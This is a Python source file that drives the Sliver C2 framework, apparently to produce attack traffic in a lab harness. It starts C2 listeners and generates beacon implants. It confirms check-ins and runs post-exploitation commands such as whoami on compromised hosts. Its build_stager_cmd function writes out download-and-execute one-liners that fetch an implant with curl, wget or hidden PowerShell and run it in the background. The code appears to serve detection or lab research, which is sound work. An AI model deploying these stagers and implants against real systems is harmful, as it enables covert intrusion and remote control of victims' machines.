"""Sliver C2 driver for the real-framework attack harness (Sub-project 1).

Pure, host-free seams (implant_name, build_stager_cmd, pick_beacon, redact,
confirm_logic) are unit-tested. The live subcommands (prep, confirm) talk to a
running sliver-server over sliver-py gRPC and are exercised by the Task 12 smoke.
sliver-py is imported lazily inside the live functions so the pure seams import
without it.
"""

import argparse
import asyncio
import fcntl
import json
import os
import re
import sys
import tempfile
import time
from types import SimpleNamespace

# C2 (reverse) listener bind host == operator/LHOST == sear.
LISTENER_HOST = "10.10.20.20"
# Pinned C2 listener ports (the implant beacons back here). The HTTP STAGER that
# serves the implant binary is a SEPARATE, OS-assigned port owned by sliver_c2.sh.
C2_PORTS = {"http": 8443, "mtls": 8888}
# Operator config (contents are secret; the path is not). Overridable for tests.
DEFAULT_CFG = os.path.expanduser("~/.sliver-client/configs/butcher_localhost.cfg")
# Implant binaries are written OUTSIDE any results dir, mode 0600.
IMPLANT_DIR = os.path.expanduser("~/.sliver-implants")

# Allowlist for prep/confirm JSON output (Flow-1 fields + confirm fields). This is
# NOT the meta.json/durable-log allowlist (enforced by run_framework_attack); it is
# what the driver may emit on its (command-substitution-captured) stdout. Secrets
# (cfg, cert/key, implant bytes, listener token) are never placed in these dicts.
ALLOWED = {
    "implant_name", "implant_id", "listener_id", "stager_url", "stager_path",
    "checked_in", "id", "tasks_ok",
}


def implant_name(transport: str, os_: str, target_ip: str, run_id: str) -> str:
    raw = f"slv_{transport}_{os_}_{target_ip.replace('.', '_')}_{run_id}"
    return re.sub(r"[^a-z0-9_]", "_", raw.lower())


def build_stager_cmd(os_: str, url: str, name: str) -> str:
    if os_ == "linux":
        p = f"/tmp/{name}"
        return (f"( curl -fsS {url} -o {p} || wget -qO {p} {url} ) && "
                f"chmod +x {p} && setsid nohup {p} >/dev/null 2>&1 < /dev/null &")
    if os_ == "windows":
        p = f"$env:TEMP\\{name}"
        return ("powershell -NoP -W Hidden -C "
                f"\"Invoke-WebRequest -UseBasicParsing {url} -OutFile '{p}'; "
                f"Start-Process -WindowStyle Hidden '{p}'\"")
    raise ValueError(f"unknown os: {os_}")


def pick_beacon(items, name, run_start):
    for it in items:
        if getattr(it, "name", None) == name and getattr(it, "first_contact", 0) >= run_start:
            return it
    return None


def redact(d):
    return {k: v for k, v in d.items() if k in ALLOWED}


def confirm_logic(items, name, run_start):
    """Decide check-in from the merged beacon+session list. A beacon/session is
    ours only if its name matches AND it first contacted at/after this run start
    (so a stale same-name implant from a prior run does not count)."""
    hit = pick_beacon(items, name, run_start)
    if hit is None:
        return {"checked_in": False, "id": None}
    return {"checked_in": True, "id": getattr(hit, "id", None)}


# --------------------------------------------------------------------------- #
# Live subcommands (sliver-py). Imported lazily so the pure seams need no sliver.
# --------------------------------------------------------------------------- #

def _c2_port(transport):
    try:
        return C2_PORTS[transport]
    except KeyError:
        raise ValueError(f"unknown transport: {transport}")


def _implant_config(client_pb2, transport, os_, name, port):
    cfg = client_pb2.ImplantConfig()
    cfg.Name = name
    cfg.GOOS = "windows" if os_ == "windows" else "linux"
    cfg.GOARCH = "amd64"
    cfg.IsBeacon = True
    cfg.BeaconInterval = 5 * 10 ** 9   # 5s, nanoseconds (Go time.Duration)
    cfg.BeaconJitter = 3 * 10 ** 9     # 3s jitter
    cfg.Format = client_pb2.OutputFormat.Value("EXECUTABLE")
    c2 = cfg.C2.add()
    c2.Priority = 0
    c2.URL = (f"http://{LISTENER_HOST}:{port}" if transport == "http"
              else f"mtls://{LISTENER_HOST}:{port}")
    cfg.FileName = name + (".exe" if os_ == "windows" else "")
    return cfg


def _write_implant(name, data):
    os.makedirs(IMPLANT_DIR, mode=0o700, exist_ok=True)
    path = os.path.join(IMPLANT_DIR, name)
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "wb") as f:
        f.write(data)
    os.chmod(path, 0o600)
    return path


async def _ensure_listener(client, transport, port):
    """Idempotently return the job id of the C2 listener on `port`, starting it
    if absent. Caller holds the flock so two concurrent preps cannot both start."""
    existing = await client.job_by_port(port)
    if existing is not None:
        return existing.ID
    if transport == "http":
        lst = await client.start_http_listener(host=LISTENER_HOST, port=port)
    elif transport == "mtls":
        lst = await client.start_mtls_listener(host=LISTENER_HOST, port=port)
    else:
        raise ValueError(f"unknown transport: {transport}")
    return lst.JobID


async def _prep(args):
    from sliver import SliverClient, SliverClientConfig, client_pb2

    cfg_path = os.environ.get("SLIVER_CFG", DEFAULT_CFG)
    config = SliverClientConfig.parse_config_file(cfg_path)
    client = SliverClient(config)
    await client.connect()

    port = _c2_port(args.transport)
    lock_path = os.path.join(tempfile.gettempdir(),
                             f"sliver_listener_{args.transport}_{port}.lock")
    lock_f = open(lock_path, "w")
    try:
        fcntl.flock(lock_f, fcntl.LOCK_EX)
        listener_id = await _ensure_listener(client, args.transport, port)
    finally:
        fcntl.flock(lock_f, fcntl.LOCK_UN)
        lock_f.close()

    impl_cfg = _implant_config(client_pb2, args.transport, args.os_, args.name, port)
    gen = await client.generate_implant(impl_cfg)
    stager_path = _write_implant(args.name, gen.File.Data)

    out = {
        "implant_name": args.name,
        "implant_id": gen.File.Name,
        "listener_id": listener_id,
        # port 0 is a placeholder; sliver_c2.sh serves the binary on its own
        # OS-assigned stager port and builds the real fetch URL itself.
        "stager_url": f"http://{LISTENER_HOST}:0/{args.name}",
        "stager_path": stager_path,
    }
    print(json.dumps(redact(out)))


async def _collect(client):
    """Merge live beacons and sessions into adapter objects pick_beacon consumes
    (.name, .first_contact, .id, .kind). An mTLS implant may register as a
    session rather than a beacon, so both collections are polled."""
    items = []
    for b in await client.beacons():
        items.append(SimpleNamespace(name=b.Name, first_contact=b.FirstContact,
                                     id=b.ID, kind="beacon"))
    for s in await client.sessions():
        items.append(SimpleNamespace(name=s.Name, first_contact=s.FirstContact,
                                     id=s.ID, kind="session"))
    return items


async def _post_ex(client, item):
    """Best-effort post-exploitation (whoami/ifconfig/ls) to generate C2 task
    traffic. tasks_ok is recorded but does NOT gate success (checked_in only)."""
    try:
        if getattr(item, "kind", None) == "session":
            interactive = await client.interact_session(item.id)
        else:
            interactive = await client.interact_beacon(item.id)
        if interactive is None:
            return False
        await interactive.ifconfig()
        await interactive.ls(".")
        await interactive.execute("whoami", [], True)
        return True
    except Exception:
        return False


async def _confirm(args):
    from sliver import SliverClient, SliverClientConfig

    config = SliverClientConfig.parse_config_file(os.environ.get("SLIVER_CFG", DEFAULT_CFG))
    client = SliverClient(config)
    await client.connect()

    decision = {"checked_in": False, "id": None}
    matched = None
    deadline = time.time() + args.timeout
    while time.time() < deadline:
        items = await _collect(client)
        decision = confirm_logic(items, args.name, args.run_start)
        if decision["checked_in"]:
            matched = next((it for it in items
                            if getattr(it, "id", None) == decision["id"]), None)
            break
        await asyncio.sleep(3)

    tasks_ok = False
    if decision["checked_in"] and matched is not None:
        tasks_ok = await _post_ex(client, matched)
        # dwell a number of beacon intervals so the positive C2 window is populated
        await asyncio.sleep(max(0, args.dwell) * 8)

    print(json.dumps(redact({"checked_in": decision["checked_in"],
                             "id": decision["id"], "tasks_ok": tasks_ok})))
    return decision["checked_in"]


def _build_parser():
    p = argparse.ArgumentParser(prog="sliver_c2.py")
    sub = p.add_subparsers(dest="cmd", required=True)
    pp = sub.add_parser("prep")
    pp.add_argument("--transport", required=True)
    pp.add_argument("--os", dest="os_", required=True)
    pp.add_argument("--name", required=True)
    pp.add_argument("--run-id", dest="run_id", required=True)
    pp.add_argument("--target-ip", dest="target_ip", required=True)
    cp = sub.add_parser("confirm")
    cp.add_argument("--name", required=True)
    cp.add_argument("--run-id", dest="run_id", required=True)
    cp.add_argument("--timeout", type=int, default=120)
    cp.add_argument("--run-start", dest="run_start", type=float, required=True)
    cp.add_argument("--dwell", type=int, default=3)
    return p


def main(argv=None):
    args = _build_parser().parse_args(argv)
    if args.cmd == "prep":
        try:
            asyncio.run(_prep(args))
        except Exception as e:  # never echo cfg/cert/key/implant bytes
            sys.stderr.write("prep failed: %s\n" % type(e).__name__)
            if os.environ.get("SLIVER_DEBUG"):
                import traceback
                traceback.print_exc()
            sys.exit(2)
    elif args.cmd == "confirm":
        try:
            ok = asyncio.run(_confirm(args))
        except Exception as e:  # never echo cfg/cert/key/implant bytes
            sys.stderr.write("confirm failed: %s\n" % type(e).__name__)
            if os.environ.get("SLIVER_DEBUG"):
                import traceback
                traceback.print_exc()
            sys.exit(2)
        sys.exit(0 if ok else 1)
    else:
        sys.stderr.write("unknown cmd\n")
        sys.exit(2)


if __name__ == "__main__":
    main()
